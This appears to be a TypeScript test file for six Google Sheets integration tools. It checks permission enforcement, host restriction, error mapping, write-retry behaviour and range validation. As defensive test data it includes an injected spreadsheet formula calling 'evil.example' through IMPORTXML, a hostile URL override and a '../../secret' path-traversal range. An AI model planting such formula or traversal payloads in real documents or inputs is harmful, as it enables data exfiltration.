import { test } from 'node:test';
import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import { sheetsTools, sheetsPermission } from '../../packages/integrations/src/sheets.ts';
import { identifyGoogle } from '../../packages/integrations/src/google-identity.ts';
import { startSheetsFixture } from '../../packages/test-fixtures/src/sheets.ts';
import { boundedHttp } from '../../packages/integration-core/src/http.ts';

test('Sheets six bounded HTTP tools enforce scopes/projection, RAW values, error mapping and no write retry', async () => {
  const fixture = await startSheetsFixture('local');
  const context = () => ({ http: boundedHttp({ base: fixture.origin, allowedHosts: [], token: fixture.token, fixture: { mode: 'local', exactOrigin: fixture.origin } }),
    requestId: randomUUID(), installationId: 0, permissions: [sheetsPermission] });
  try {
    assert.equal((await identifyGoogle(context().http)).reference, 'google-fixture-subject');
    assert.equal(sheetsTools.length, 6);
    for (const tool of sheetsTools) {
      assert.ok(!JSON.stringify(await tool.execute(context(), tool.example)).includes('must-not-return'));
      await assert.rejects(() => tool.execute(context(), { ...tool.example, url: 'https://evil.example' }), { code: 'INVALID_INPUT' });
      const count = fixture.calls.length;
      await assert.rejects(() => tool.execute({ ...context(), permissions: [] }, tool.example), { code: 'PERMISSION_REQUIRED' });
      assert.equal(fixture.calls.length, count);
      fixture.setFailure(503);
      await assert.rejects(() => tool.execute(context(), tool.example), { code: 'PROVIDER_ERROR' });
      assert.equal(fixture.calls.length - count, tool.risk === 'write' ? 1 : 2);
      fixture.setFailure(0);
    }
    const update = sheetsTools.find(tool => tool.slug === 'sheets_update_values')!;
    await update.execute(context(), { ...update.example, values: [['=IMPORTXML("https://evil.example","//x")', false]] });
    assert.match(JSON.stringify(fixture.calls.at(-1)?.body), /IMPORTXML/);
    const count = fixture.calls.length;
    for (const range of ['Sheet1!A:A', 'Sheet1!1:2', 'Sheet1!A1:ZZZ9999999', 'Sheet1!B2:A1', '[external]Sheet1!A1:B2', 'Sheet1', '../../secret', 'Sheet1!A0:B2']) {
      await assert.rejects(() => update.execute(context(), { ...update.example, range }), { code: 'INVALID_INPUT' });
    }
    await assert.rejects(() => update.execute(context(), { ...update.example, range: 'Sheet1!A1:A1', values: [[1, 2]] }), { code: 'INVALID_INPUT' });
    const batch = sheetsTools.find(tool => tool.slug === 'sheets_batch_get_values')!;
    await assert.rejects(() => batch.execute(context(), { ...batch.example, ranges: ['Sheet1!A1:B2', 'Sheet1!A1:B2'] }), { code: 'INVALID_INPUT' });
    assert.equal(fixture.calls.length, count);
    const metadata = sheetsTools.find(tool => tool.slug === 'sheets_get_sheet_metadata')!;
    await assert.rejects(() => metadata.execute(context(), { ...metadata.example, sheetId: 99 }), { code: 'NOT_FOUND' });
  } finally { await fixture.close(); }
});

test('Sheets rejects wrong-document metadata and oversized returned ranges rather than forwarding unrequested data', async () => {
  const base = { requestId: randomUUID(), installationId: 0, permissions: [sheetsPermission] };
  const get = sheetsTools.find(tool => tool.slug === 'sheets_get_values')!;
  await assert.rejects(() => get.execute({ ...base, http: { async request() {
    return { data: { range: 'Sheet1!A1:A1', values: [['one', 'extra']] }, headers: {} };
  } } }, { spreadsheetId: 'fixture_spreadsheet_123', range: 'Sheet1!A1:A1' }), { code: 'PROVIDER_ERROR' });
  const metadata = sheetsTools.find(tool => tool.slug === 'sheets_get_spreadsheet')!;
  await assert.rejects(() => metadata.execute({ ...base, http: { async request() {
    return { data: { spreadsheetId: 'different_document_123', properties: { title: 'Wrong document' }, sheets: [] }, headers: {} };
  } } }, metadata.example), { code: 'PROVIDER_ERROR' });
  const batch = sheetsTools.find(tool => tool.slug === 'sheets_batch_get_values')!;
  await assert.rejects(() => batch.execute({ ...base, http: { async request() {
    return { data: { spreadsheetId: 'fixture_spreadsheet_123', valueRanges: [] }, headers: {} };
  } } }, batch.example), { code: 'PROVIDER_ERROR' });
});
